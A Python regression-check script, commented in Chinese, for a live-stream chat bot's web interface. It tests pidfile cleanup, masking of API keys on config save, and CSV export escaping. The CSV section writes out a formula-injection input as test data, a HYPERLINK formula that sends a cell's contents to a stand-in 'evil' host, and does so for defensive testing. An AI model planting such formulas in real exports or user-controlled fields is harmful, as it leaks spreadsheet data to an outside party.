"""第 61 轮：三个实测出来的真 bug。

1. **`cleanup_all_stale_pidfiles()` 无条件删除所有 pidfile** —— 名字里有 stale，
   实际不判死活。WebUI 重启（systemd/nohup 重拉、开发模式关窗口）后房间 Bot
   是**子进程**，父进程死了它照样活着 → 新进程 3 秒后把活 Bot 的 pidfile 删了
   → 判定「已停止」→ 自动再起一个 → **同一个直播间两个 Bot**，礼物记两遍、
   弹幕回两遍，旧的那个谁也停不掉。

2. **非管理员保存房间配置会把 LLM api_key 写成 `********`**
   后端按角色脱敏 → 前端把整个对象原样 POST 回来 → `update_config_from_dict`
   直接 update。实测：GET 回来 `api_key='********'`，POST 回去磁盘就变成
   `********`。这个房间的 AI 回复从此失效，而界面上显示的还是掩码，
   用户完全看不出被改坏了。

3. **弹幕 CSV 导出可被公式注入**
   昵称/弹幕是观众可控的。`=HYPERLINK(...)` 这类内容会被 Excel 当公式执行
   （CSV injection）。数字原样放行，文本以 `= + - @ \\t \\r` 开头的加前导单引号。

用法: ./.venv/Scripts/python.exe scripts/check_pidfile_and_mask.py
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

SCRATCH = Path("C:/Users/shinshi/AppData/Local/hermes/cache/scratch/pid_mask")
FAILS: list[str] = []
N = {"ok": 0}
ROOM = "1946287911"


def ok(name: str, cond: bool, extra=None) -> None:
    if cond:
        N["ok"] += 1
        print(f"  OK   {name}")
    else:
        FAILS.append(name)
        print(f"  FAIL {name}" + ("" if extra is None else f" -> {extra!r}"))


def main() -> int:
    from app import process_manager as pm

    if SCRATCH.exists():
        shutil.rmtree(SCRATCH)
    base = SCRATCH / "rooms" / ROOM
    base.mkdir(parents=True, exist_ok=True)
    pm.set_rooms_base_dir(str(SCRATCH))

    alive = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        # ── [1] 活着的 Bot 的 pidfile 不能被删 ──────────────────
        print("[1] cleanup_all_stale_pidfiles 不能删活着进程的 pidfile")
        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").write_text(
            json.dumps({"ts": int(time.time()), "pid": alive.pid, "live": False}),
            encoding="utf-8")
        # 注意：心跳必须**同时**有 pid 和新鲜的 ts。只靠 os.kill(pid, 0) 不行 ——
        # Windows 上它对刚退出的进程也返回成功（实测），那会把「崩了」判成「活着」。
        pm.cleanup_all_stale_pidfiles()
        ok("pidfile 被保留（否则 WebUI 重启会起第二个 Bot，统计翻倍）",
           (base / "bot.pid").exists())
        ok("pidfile 内容没被改动",
           (base / "bot.pid").read_text(encoding="utf-8").strip() == str(alive.pid))
        ok("room_status 仍然报 running（auto-start 会跳过它）",
           pm.room_status(ROOM) == "running", pm.room_status(ROOM))

        # ── [2] 死进程 / pid 复用 仍要清掉 ──────────────────────
        print("[2] 死进程与 pid 复用的残留必须清掉")
        dead = subprocess.Popen([sys.executable, "-c", "pass"])
        dead.wait()
        # 心跳**新鲜**但进程已退出（Windows 上 os.kill(pid,0) 对刚退出的进程
        # 仍然返回成功，实测）—— 这时判不出来，会短暂保留 pidfile。
        # 这是**有意的取舍**：窗口被 `_PIDFILE_HB_FRESH` 严格限住（90s），
        # 之后巡检的 `_HEARTBEAT_STALE_SECONDS`(180s) 会接管并重启房间。
        # 反过来（一律删）会起第二个 Bot，**统计翻倍且永久**，比短暂误判更糟。
        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").write_text(
            json.dumps({"pid": alive.pid, "ts": int(time.time())}), encoding="utf-8")
        alive_ok, why = pm._pidfile_owner_is_live(base, alive.pid)
        ok("心跳新鲜 + pid 存活 -> 判活着（避免重复启动）", alive_ok, why)
        ok("误判窗口有上限（<= 180s 的巡检阈值）",
           pm._PIDFILE_HB_FRESH < 180.0, pm._PIDFILE_HB_FRESH)

        # 心跳过期一点点就已经按残留处理
        (base / "bot_status.json").write_text(
            json.dumps({"pid": alive.pid, "ts": int(time.time()) - 120}), encoding="utf-8")
        pm.cleanup_all_stale_pidfiles()
        ok("心跳过期 120s -> 清掉", not (base / "bot.pid").exists())

        # 崩溃很久：心跳过期
        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").write_text(
            json.dumps({"pid": alive.pid, "ts": int(time.time()) - 600}), encoding="utf-8")
        pm.cleanup_all_stale_pidfiles()
        ok("心跳过期 10 分钟 -> 按残留清掉（不然房间永远显示运行中）",
           not (base / "bot.pid").exists())

        # PID 复用：pidfile 里的 pid 被别的程序占了，而心跳早就停了。
        # **判据是心跳**，不是「pid 活着」—— 心跳过期就说明这个房间没有 Bot 在干活。
        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").write_text(
            json.dumps({"pid": alive.pid + 1, "ts": int(time.time()) - 600}), encoding="utf-8")
        pm.cleanup_all_stale_pidfiles()
        ok("心跳早就过期 + pidfile 的 pid 被别人复用 -> 按残留删掉",
           not (base / "bot.pid").exists())

        # 心跳文件缺失：分两种，**不能一律清掉**。
        # 这个分支以前的写法是「没有心跳 = 无法证明活着 = 删」。实测的后果是：
        # `cleanup_all_stale_pidfiles()` 在 WebUI 启动 3 秒后就跑，而 Bot 从
        # Popen 到写出第一份心跳之间有一个窗口 —— 删掉它之后界面显示「已停止」，
        # 再起一个，同一个直播间两个 Bot、旧那个 pidfile 没了谁都停不掉。
        # 现在：pidfile 很新 → 保留（刚启动）；pidfile 很久没更新 → 清掉（PID 复用）。
        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").unlink(missing_ok=True)
        pm.cleanup_all_stale_pidfiles()
        ok("没有心跳但 pidfile 是刚写的（Bot 刚启动）-> 保留，不许起第二个 Bot",
           (base / "bot.pid").exists())

        (base / "bot.pid").write_text(str(alive.pid), encoding="utf-8")
        (base / "bot_status.json").unlink(missing_ok=True)
        old = time.time() - pm._STALE_PIDFILE_GRACE - 60
        os.utime(base / "bot.pid", (old, old))
        pm.cleanup_all_stale_pidfiles()
        ok("没有心跳且 pidfile 很旧 -> 清掉（PID 复用不许永远占着「运行中」）",
           not (base / "bot.pid").exists())

        # 坏 pidfile（乱码）不能抛
        (base / "bot.pid").write_text("not-a-pid", encoding="utf-8")
        try:
            pm.cleanup_all_stale_pidfiles()
            ok("乱码 pidfile 不抛异常", True)
        except Exception as exc:  # noqa: BLE001
            ok("乱码 pidfile 不抛异常", False, exc)
        ok("乱码 pidfile 被清掉", not (base / "bot.pid").exists())
    finally:
        alive.kill()
        alive.wait()

    # ── [3] 掩码密钥不许写回配置文件 ──────────────────────────
    print("[3] 掩码 `********` 不能被当成真密钥写进配置")
    from app.config import load_config, update_config_from_dict

    room_cfg = SCRATCH / "rooms" / ROOM / "config.yaml"
    src = yaml.safe_load((ROOT / "rooms" / ROOM / "config.yaml").read_text(encoding="utf-8"))
    src["storage"] = {"sqlite_path": "data/bot.db"}
    src["llm"] = dict(src.get("llm") or {}, enabled=True, api_key="sk-REAL-123456",
                      model="gpt-4o-mini")
    src["web_ui"] = dict(src.get("web_ui") or {}, username="ayabot", password="pw1",
                         api_token="tok-REAL")
    room_cfg.write_text(yaml.safe_dump(src, allow_unicode=True, sort_keys=False),
                       encoding="utf-8")

    # 复刻前端 saveRoomConfig：把 GET 回来的整份对象（含掩码）原样 POST
    cfg_obj = load_config(str(room_cfg))
    from app.config import config_to_dict
    body = config_to_dict(cfg_obj)
    got_key = (body.get("llm") or {}).get("api_key")
    ok("前提：config_to_dict 里带着真密钥", got_key == "sk-REAL-123456", got_key)

    body["llm"]["api_key"] = "********"          # 非管理员看到的掩码
    body["web_ui"]["api_token"] = "********"
    body["features"] = dict(body.get("features") or {})
    update_config_from_dict(body, str(room_cfg))

    disk = yaml.safe_load(room_cfg.read_text(encoding="utf-8"))
    ok("llm.api_key 没被掩码覆盖", (disk.get("llm") or {}).get("api_key") == "sk-REAL-123456",
       (disk.get("llm") or {}).get("api_key"))
    ok("web_ui.api_token 没被掩码覆盖",
       (disk.get("web_ui") or {}).get("api_token") == "tok-REAL",
       (disk.get("web_ui") or {}).get("api_token"))
    ok("web_ui.password 没被掩码覆盖",
       (disk.get("web_ui") or {}).get("password") == "pw1",
       (disk.get("web_ui") or {}).get("password"))

    # 真改密钥仍然要生效（别把功能一起锁死）
    body["llm"]["api_key"] = "sk-NEW-777"
    update_config_from_dict(body, str(room_cfg))
    disk = yaml.safe_load(room_cfg.read_text(encoding="utf-8"))
    ok("用户真的填了新密钥 -> 正常写入",
       (disk.get("llm") or {}).get("api_key") == "sk-NEW-777",
       (disk.get("llm") or {}).get("api_key"))

    # 空串是「清空密钥」，必须照写（否则用户清不掉）
    body["llm"]["api_key"] = ""
    update_config_from_dict(body, str(room_cfg))
    disk = yaml.safe_load(room_cfg.read_text(encoding="utf-8"))
    ok("空串（用户主动清空）照写", (disk.get("llm") or {}).get("api_key") == "",
       (disk.get("llm") or {}).get("api_key"))

    # ── [4] CSV 公式注入 ──────────────────────────────────────
    print("[4] 弹幕 CSV 导出：观众可控字段不能变成 Excel 公式")
    from app.storage import StatsStore
    from app.web import server as srv

    db = SCRATCH / "rooms" / ROOM / "data" / "bot.db"
    db.parent.mkdir(parents=True, exist_ok=True)
    if db.exists():
        db.unlink()
    st = StatsStore(str(db))
    evil = [
        ("=HYPERLINK(\"http://evil/?d=\"&A1,\"点我\")", "普通弹幕"),
        ("+1+1", "@SUM(A1)"),
        ("-2+3", "\t制表符开头"),
        ("正常昵称", "普通内容"),
    ]
    for i, (name, content) in enumerate(evil):
        st.record_danmaku(ts=1796000000 + i, uid=100 + i, uname=name, content=content,
                          max_entries=0)
    st.close()

    csv_text = srv._danmaku_export_blocking(db, "", "", True, None)
    lines = [ln for ln in csv_text.splitlines()[1:] if ln.strip()]
    ok("导出 4 行", len(lines) == 4, len(lines))
    joined = "\n".join(lines)
    ok("`=` 开头的昵称被加上前导单引号",
       "'=HYPERLINK" in joined, lines[0][:60])
    ok("`+` 开头被转义", "'+1+1" in joined, lines[1][:60])
    ok("`@` 开头被转义", "'@SUM(A1)" in joined, lines[1][:60])
    ok("`-` 开头的昵称也被转义", "\"'-2+3\"" in joined or "'-2+3" in joined, lines[2][:60])
    ok("制表符开头的正文被转义", "'\t制表符开头" in joined, repr(lines[2][:60]))
    ok("正常昵称/内容不受影响（没被乱加引号）",
       "正常昵称" in joined and "'正常昵称" not in joined, lines[3][:60])
    # 数字不受影响
    ok("_csv_cell 对数字原样放行（负数不该被加引号）",
       srv._csv_cell(-5) == -5 and srv._csv_cell(3.5) == 3.5)
    ok("_csv_cell 对普通字符串原样返回", srv._csv_cell("abc") == "abc")
    ok("_csv_cell 把 None 变空串", srv._csv_cell(None) == "")

    # ── [5] 结构断言 ─────────────────────────────────────────
    print("[5] 结构：这些防护不许被「顺手简化」掉")
    PM = (ROOT / "app" / "process_manager.py").read_text(encoding="utf-8")
    fn = PM[PM.index("def cleanup_all_stale_pidfiles"):]
    fn = fn[:fn.index("\n# ──")] if "\n# ──" in fn else fn[:3000]
    ok("抽出可测的判定函数 _pidfile_owner_is_live", "_pidfile_owner_is_live(" in fn)
    ok("用心跳 pid 交叉验证（防 PID 复用）", "hb_pid != pid" in PM)
    ok("用心跳新鲜度兜住 Windows 的 PID 假阳性", "_PIDFILE_HB_FRESH" in PM)
    ok("活着的 Bot 会写日志说明", "保留 pidfile 不重复启动" in fn)

    CFG = (ROOT / "app" / "config.py").read_text(encoding="utf-8")
    ok("config 里有掩码常量", '_SECRET_MASK = "********"' in CFG)
    # 断言「web_ui 与 llm 两段都过滤掩码」必须按 **AST 行为**判，不能数字面量：
    # 这两段现在统一走 `_merge_section(..., drop_secrets=True)`（以前是分别调
    # `_drop_masked_secrets(raw[...])`），字面量计数会误红成 0。
    import ast as _ast

    _tree = _ast.parse(CFG)
    _fn = next(n for n in _ast.walk(_tree)
               if isinstance(n, _ast.FunctionDef) and n.name == "update_config_from_dict")
    _guarded: set[str] = set()
    for _node in _ast.walk(_fn):
        if not isinstance(_node, _ast.If):
            continue
        _test = _node.test
        # 形如 `if "web_ui" in raw:`
        if not (isinstance(_test, _ast.Compare)
                and isinstance(_test.left, _ast.Constant)
                and isinstance(_test.left.value, str)
                and len(_test.comparators) == 1
                and isinstance(_test.comparators[0], _ast.Name)
                and _test.comparators[0].id == "raw"):
            continue
        _key = _test.left.value
        for _sub in _ast.walk(_node):
            if isinstance(_sub, _ast.keyword) and _sub.arg == "drop_secrets" \
                    and isinstance(_sub.value, _ast.Constant) and _sub.value.value is True:
                _guarded.add(_key)
            if isinstance(_sub, _ast.Call) and isinstance(_sub.func, _ast.Name) \
                    and _sub.func.id == "_drop_masked_secrets":
                _guarded.add(_key)
    ok("web_ui 与 llm 两段都过滤掩码",
       {"web_ui", "llm"} <= _guarded, sorted(_guarded))

    SRV = (ROOT / "app" / "web" / "server.py").read_text(encoding="utf-8")
    exp = SRV[SRV.index("def _danmaku_export_blocking"):]
    exp = exp[:exp.index("\ndef ")]
    ok("导出里每个文本列都过 _csv_cell", exp.count("_csv_cell(") >= 3,
       exp.count("_csv_cell("))

    # ── [6] 数值解析不许抛（JSON 里的 Infinity/NaN 是合法的）────────
    print("[6] _safe_int 必须吃掉 OverflowError")
    from app.web.server import _safe_int as srv_safe_int
    from app.danmaku_xml import _safe_int as xml_safe_int
    from app.bot import _safe_int as bot_safe_int

    for name, fn, val in (
        ("server", srv_safe_int, float("inf")),
        ("server", srv_safe_int, float("-inf")),
        ("server", srv_safe_int, float("nan")),
        ("bot", bot_safe_int, float("inf")),
        ("xml", xml_safe_int, "inf"),
        ("xml", xml_safe_int, "1e400"),
        ("xml", xml_safe_int, "-1e400"),
    ):
        try:
            got = fn(val)
            ok(f"{name}._safe_int({val!r}) 不抛且返回 int", isinstance(got, int), got)
        except Exception as exc:  # noqa: BLE001
            ok(f"{name}._safe_int({val!r}) 不抛且返回 int", False, exc)

    print()
    if FAILS:
        print(f"FAILED: {len(FAILS)}")
        for f in FAILS:
            print(" -", f)
        return 1
    print(f"PIDFILE / MASK / CSV OK ({N['ok']} checks)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
